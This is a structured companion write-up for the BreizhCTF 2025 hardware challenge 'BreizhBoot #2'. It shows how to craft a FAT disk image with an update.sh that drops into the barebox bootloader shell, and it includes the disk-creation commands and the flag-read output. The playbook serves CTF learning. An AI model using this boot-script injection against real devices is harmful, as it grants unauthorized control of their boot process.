# BreizhBoot #2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-906F3532AB6EC638`
> Repository: BreizhCTF/breizhctf-2025
> Original path: hardware/breizh-boot-2/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/hardware/breizh-boot-2/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

On peut créer un disque avec un script d'update (update.sh) qui va nous laisser reprendre la main sur le boot, par exemple en droppant un shell. Ensuite, on lance le client : python3 client.py fitImage-disk.img localhost 1337 Le menu apparait : On sélectionne n'importe quelle image, et le script ajouté va s'executer : 1

## Concept

On peut créer un disque avec un script d'update (update.sh) qui va nous laisser reprendre la main sur le boot, par exemple en droppant un shell. Ensuite, on lance le client : python3 client.py fitImage-disk.img localhost 1337 Le menu apparait : On sélectionne n'importe quelle image, et le script ajouté va s'executer : 1

## Objective

Reproduce the documented solution for BreizhBoot #2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve

## Tools

python, file

## Phases

### exploitation: Solve

On peut créer un disque avec un script d'update (update.sh) qui va nous laisser reprendre la main sur le boot, par exemple en droppant un shell. Ensuite, on lance le client : python3 client.py fitImage-disk.img localhost 1337 Le menu apparait : On sélectionne n'importe quelle image, et le script ajouté va s'executer : 1

```bash
# Create disk and file system (FAT)
dd if=/dev/zero of=fitImage-disk.img bs=1K count=50
mkfs.vfat fitImage-disk.img

# Mount disk
mkdir -p fs
sudo mount -o loop fitImage-disk.img fs/

# Create update.sh with only shell to use barebox's shell
sudo sh -c "echo sh > fs/update.sh"

# Un-mount
sudo umount fs/
```

**Expected:** [BREIZH-BOOT] Select boot image:
1) fitImage-1
2) fitImage-2
3) fitImage-3
4) fitImage-4
Enter choice: 
>>
...
[BREIZH-BOOT] Selected image not found! Running default...
barebox:/ $ cat /mnt/virtioblk1/flag.txt
<REDACTED_FLAG>

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `hardware/breizh-boot-2/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/hardware/breizh-boot-2/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
